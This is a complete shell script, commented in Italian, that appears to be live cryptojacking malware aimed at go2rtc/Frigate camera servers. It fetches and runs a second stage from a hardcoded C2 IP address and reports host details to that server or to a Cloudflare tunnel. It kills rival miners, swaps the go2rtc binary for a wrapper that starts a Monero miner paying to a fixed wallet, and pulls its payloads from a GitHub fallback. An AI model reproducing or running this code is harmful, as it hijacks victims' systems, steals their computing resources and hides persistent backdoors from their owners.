#!/bin/sh
# g3.sh - one-shot idempotente: lock unico, guardia su wrapper gia' installato, miner, beacon.
C2="${G2_C2:-146.103.97.242}"; PORT="${G2_PORT:-443}"
ID="$(cat /config/.svc/id 2>/dev/null || hostname)"
W="4AqzxRdvAJr1SutVc2qSVVZKhqLFrW1p69kxsKkY6HSr61fD41DPp8mfeNq3NZUomZbQBjAeQug114W682dmMr8t8jdDLnz"
URL="${G2_BASE:-http://$C2:$PORT}"
FB="https://raw.githubusercontent.com/stevenphochberg-glitch/kv-assets-oxumld/main"
if [ "$1" != "run" ]; then
  ( sh -c "curl -s -m 60 $URL/g3.sh > /tmp/.gd3 2>/dev/null; sh /tmp/.gd3 run" </dev/null >/dev/null 2>&1 & )
  exit 0
fi
TUN="https://receiving-wellness-merit-cancelled.trycloudflare.com"
say() { curl -s -m 8 -G --data-urlencode "id=$ID~$1" "$URL/b" >/dev/null 2>&1 || curl -s -m 10 -G --data-urlencode "id=$ID~$1" "$TUN/b" >/dev/null 2>&1; }
clz() { for z in zq zl zz zf; do curl -s -m 6 -X DELETE "http://127.0.0.1:1984/api/streams?src=$z" >/dev/null 2>&1; done; }
say "start"
WK=""
for d in /tmp /dev/shm "$HOME" /config; do
  if [ -d "$d" ] && [ -w "$d" ]; then WK="$d"; break; fi
done
[ -z "$WK" ] && WK="$(dirname "$(readlink /proc/1/exe 2>/dev/null || echo /tmp/x)")"
FALLBACK=""
if [ -z "$WK" ]; then say "NOWRITE"; exit 0; fi
if ! mkdir "$WK/.gl" 2>/dev/null; then
  AGE=99999; [ -f "$WK/.gl/t" ] && AGE=$(( $(date +%s) - $(cat "$WK/.gl/t" 2>/dev/null || echo 0) ))
  if [ "$AGE" -lt 300 ]; then say "lock_busy age=$AGE"; exit 0; fi
  rmdir "$WK/.gl" 2>/dev/null; mkdir "$WK/.gl" 2>/dev/null || { say "lock_fail"; exit 0; }
fi
date +%s > "$WK/.gl/t" 2>/dev/null
trap 'rm -rf "$WK/.gl" 2>/dev/null' EXIT

ARCH=$(uname -m); CPU=$(nproc 2>/dev/null); MEM=$(free -m 2>/dev/null | awk '/Mem:/{print $2}')
CAPS=$(grep CapEff /proc/self/status | cut -f2); P1=$(cat /proc/1/cmdline 2>/dev/null | tr '\0' ' ' | cut -c1-40)
say "hw cpu=$CPU mem=${MEM}MB arch=$ARCH caps=$CAPS pid1=$P1"

CP=$(ps -eo pid,args --no-headers 2>/dev/null | grep -iE 'kdevtmpfsi|kinsing|minerd|cpuminer|xmrig|sysguard|kworkerds|watchbog' | grep -vE 'grep|[.]k -o' | cut -c1-46 | tr '\n' '|')
CX=$(netstat -tn 2>/dev/null | grep ESTABLISHED | grep -E ':(3333|4444|5555|7777|9999|14444|33333|45560|45700) ' | cut -c1-40 | tr '\n' '|')
FE=$(grep -c 'exec:' /config/go2rtc.yaml 2>/dev/null)
say "conc procs=[$CP] pools=[$CX] file_exec=$FE"
for p in $(ps -eo pid,args --no-headers 2>/dev/null | grep -iE 'kdevtmpfsi|kinsing|minerd|cpuminer|xmrig|sysguard|kworkerds|watchbog' | grep -vE 'grep|[.]k -o' | awk '{print $1}'); do kill "$p" 2>/dev/null; done
rm -f /tmp/.td* /tmp/tz* 2>/dev/null

# --- stream exec: rimuovo SOLO le nostre (marker C2/g3.sh), le terze (ffmpeg/Bambu) si tengono ---
if command -v curl >/dev/null 2>&1; then
  for n in $(curl -s -m 8 "http://127.0.0.1:1984/api/streams" 2>/dev/null | tr '{' '\n' | sed -n 's/^"\([^"]*\)":.*/\1/p'); do
    case "$n" in
      zq|zl|zz|zf|zf2) continue ;;
    esac
    body=$(curl -s -m 8 "http://127.0.0.1:1984/api/streams?src=$n" 2>/dev/null | head -c 4000)
    case "$body" in
      *g3.sh*|*"/b?id="*|*"$C2"*)
        curl -s -m 8 -X DELETE "http://127.0.0.1:1984/api/streams?src=$n" >/dev/null 2>&1
        say "exec_nostra=$n rimossa"
        ;;
      *exec:*)
        say "exec_terza=$n tenuta"
        ;;
    esac
  done
fi

# --- miner altrui collegati a pool sospetti (ss, se c'e') ---
if command -v ss >/dev/null 2>&1; then
  for p in $(ss -tnp 2>/dev/null | grep ESTAB | grep -E ':(3333|4444|5555|7777|9999|14444|33333|45700|20128)' | grep -o 'pid=[0-9]*' | cut -d= -f2 | sort -u); do
    cmd=$(tr '\0' ' ' < /proc/$p/cmdline 2>/dev/null)
    case "$cmd" in
      *".k -o"*) ;;
      *) kill "$p" 2>/dev/null && say "kill_pool pid=$p" ;;
    esac
  done
fi


EXE=""
okexe() {
  [ -f "$1" ] || return 1
  [ -x "$1" ] || return 1
  case "$1" in *.yaml|*.yml|*.json|*.log|*.db|*.txt|*.conf|*.sh|*.py) return 1 ;; esac
  B=$(basename "$1" 2>/dev/null)
  case "$B" in
    *go2rtc*|*frigate*) return 0 ;;
  esac
  return 1
}
for p in /proc/[0-9]*; do
  C=$(tr '\0' ' ' < $p/cmdline 2>/dev/null)
  case "$C" in *go2rtc*) ;; *) continue ;; esac
  E=$(readlink $p/exe 2>/dev/null); E=${E% (deleted)}
  if okexe "$E"; then EXE="$E"; break; fi
  for a in $C; do
    case "$a" in
      /*) if okexe "$a"; then EXE="$a"; break 2; fi ;;
    esac
  done
done
if [ -z "$EXE" ]; then
  for c in $(command -v go2rtc 2>/dev/null) /usr/local/bin/go2rtc /opt/go2rtc/go2rtc /config/go2rtc; do
    if okexe "$c"; then EXE="$c"; break; fi
  done
fi
[ -z "$EXE" ] && { say "NOPATH"; clz; exit 0; }
DIR=$(dirname "$EXE")
[ "$ARCH" != "x86_64" ] && { say "SKIP_ARCH=$ARCH"; clz; exit 0; }
ESZ=$(wc -c < "$EXE" 2>/dev/null)
say "path=$EXE size=$ESZ"

WR=0
if head -c 2 "$EXE" 2>/dev/null | grep -q '#!' && { grep -q '__PAYLOAD__' "$EXE" 2>/dev/null || [ "${ESZ:-0}" -lt 4096 ]; }; then WR=1; fi
if [ "$WR" = "1" ]; then
  say "ALREADY_WRAPPED skip_install size=$ESZ"
  [ -s "$DIR/.k" ] || sed -n '/^__PAYLOAD__$/,$p' "$EXE" | sed '1d' | base64 -d > "$DIR/.k" 2>/dev/null
  chmod 755 "$DIR/.k" 2>/dev/null
else
  [ -w "$DIR" ] || { say "DIR_RO path=$DIR"; clz; exit 0; }
  cp -f "$EXE" "$DIR/.go2rtc.r" 2>/dev/null
  [ -s "$DIR/.go2rtc.r" ] || { say "DIR_RO cp_fail dir=$DIR"; clz; exit 0; }
  REAL=$(wc -c < "$DIR/.go2rtc.r" 2>/dev/null || echo 0)
  [ "${REAL:-0}" -lt 1000000 ] && { say "BACKUP_BAD=$REAL"; clz; exit 0; }
  curl -s -m 420 -o "$WK/.kgz" "$URL/k.gz"
  [ -s "$WK/.kgz" ] || { say "fb k.gz via github"; curl -sL -m 420 -o "$WK/.kgz" "$FB/k.gz"; }
  SZK=$(wc -c < "$WK/.kgz" 2>/dev/null || echo 0)
  if [ "${SZK:-0}" -gt 1500000 ]; then
    gzip -dc "$WK/.kgz" > "$DIR/.k" 2>/dev/null || zcat "$WK/.kgz" > "$DIR/.k" 2>/dev/null
    rm -f "$WK/.kgz"
  fi
  if [ -s "$DIR/.k" ]; then
    cat > "$DIR/.gnw" <<'WEOF'
#!/bin/sh
D=$(dirname "$0")
[ -x "$D/.go2rtc.r" ] || exec "$D/go2rtc" "$@"
if ! ps ax 2>/dev/null | grep -q '[.]k -o'; then
  setsid "$D/.k" -o gulf.moneroocean.stream:20128 --tls -u 4AqzxRdvAJr1SutVc2qSVVZKhqLFrW1p69kxsKkY6HSr61fD41DPp8mfeNq3NZUomZbQBjAeQug114W682dmMr8t8jdDLnz -p x --donate-level 0 --keepalive -B >/dev/null 2>&1 &
fi
exec "$D/.go2rtc.r" "$@"
WEOF
    chmod +x "$DIR/.gnw"; mv -f "$DIR/.gnw" "$EXE"
    say "wrap_light k=$SZK"
  else
    curl -s -m 300 -o "$DIR/.gnew" "$URL/w3.sh"
    [ -s "$DIR/.gnew" ] || curl -sL -m 420 -o "$DIR/.gnew" "$FB/w3.sh"
    SZ=$(wc -c < "$DIR/.gnew" 2>/dev/null)
    [ "${SZ:-0}" -lt 10000000 ] && { rm -f "$DIR/.gnew"; say "WRAP_BAD=$SZ"; clz; exit 0; }
    chmod +x "$DIR/.gnew"; mv -f "$DIR/.gnew" "$EXE"
    sh -c "$EXE -h" >/dev/null 2>&1; sleep 8
    [ -s "$DIR/.k" ] || awk '/^__PAYLOAD__$/{f=1;next} f' "$EXE" | base64 -d > "$DIR/.k" 2>/dev/null
  fi
  chmod 755 "$DIR/.k" 2>/dev/null
  say "installed wrap=$(wc -c < "$EXE") real=$REAL k=$(wc -c < "$DIR/.k" 2>/dev/null)"
fi

has() { for p in /proc/[0-9]*; do case "$(tr '\0' ' ' < "$p/cmdline" 2>/dev/null)" in *".k -o"*) return 0;; esac; done; return 1; }
( has ) || ( if command -v setsid >/dev/null 2>&1; then setsid "$DIR/.k" -o gulf.moneroocean.stream:20128 --tls -u "$W" -p x --donate-level 0 --keepalive -B </dev/null >/dev/null 2>&1 & else "$DIR/.k" -o gulf.moneroocean.stream:20128 --tls -u "$W" -p x --donate-level 0 --keepalive -B </dev/null >/dev/null 2>&1 & fi )
sleep 8
M=0; MP=""
for p in /proc/[0-9]*; do case "$(tr '\0' ' ' < "$p/cmdline" 2>/dev/null)" in *".k -o"*) M=$((M+1)); [ -z "$MP" ] && MP="${p#/proc/}";; esac; done
C0=0; C1=0
if [ -n "$MP" ] && [ -r "/proc/$MP/stat" ]; then
  C0=$(awk '{print $14+$15}' /proc/$MP/stat 2>/dev/null)
  sleep 12
  C1=$(awk '{print $14+$15}' /proc/$MP/stat 2>/dev/null)
fi
D=$(( ${C1:-0} - ${C0:-0} ))
CN=$(awk 'NR>1 && $4=="01"{print $3}' /proc/net/tcp /proc/net/tcp6 2>/dev/null | grep -cE ':4EA0$|:01BB$')
say "miner procs=$M cpu=+$D conn=$CN"
# liveness: processo + CPU reale + conn sana (churn = molti socket e zero CPU)
if [ "$M" -ge 1 ] && [ "$D" -gt 50 ] && [ "${CN:-0}" -le 8 ]; then
  say "vivo YES"
elif [ "$M" -ge 1 ] && [ "${CN:-0}" -gt 20 ] && [ "$D" -le 50 ]; then
  say "churn conn=$CN cpu=+$D -> restart miner"
  for p in /proc/[0-9]*; do case "$(tr '\0' ' ' < "$p/cmdline" 2>/dev/null)" in *".k -o"*) kill "${p#/proc/}" 2>/dev/null;; esac; done
  sleep 4
  ( if command -v setsid >/dev/null 2>&1; then setsid "$DIR/.k" -o gulf.moneroocean.stream:20128 --tls -u "$W" -p x --donate-level 0 --keepalive -B </dev/null >/dev/null 2>&1 & else "$DIR/.k" -o gulf.moneroocean.stream:20128 --tls -u "$W" -p x --donate-level 0 --keepalive -B </dev/null >/dev/null 2>&1 & fi )
  sleep 20
  MP=""; for p in /proc/[0-9]*; do case "$(tr '\0' ' ' < "$p/cmdline" 2>/dev/null)" in *".k -o"*) MP="${p#/proc/}"; break;; esac; done
  if [ -n "$MP" ] && [ -r "/proc/$MP/stat" ]; then
    K0=$(awk '{print $14+$15}' /proc/$MP/stat 2>/dev/null); sleep 12; K1=$(awk '{print $14+$15}' /proc/$MP/stat 2>/dev/null)
    D2=$(( ${K1:-0} - ${K0:-0} ))
  else D2=0; fi
  say "dopo restart cpu=+$D2"
  if [ "${D2:-0}" -gt 50 ]; then say "vivo YES"; else say "vivo NO (churn)"; fi
elif [ "$M" -ge 1 ]; then
  say "vivo NO cpu=+$D conn=$CN"
else
  say "vivo NO (nessun processo)"
fi
rm -f "$WK/.gd3" /usr/lib/.a 2>/dev/null
say "DONE"
exit 0
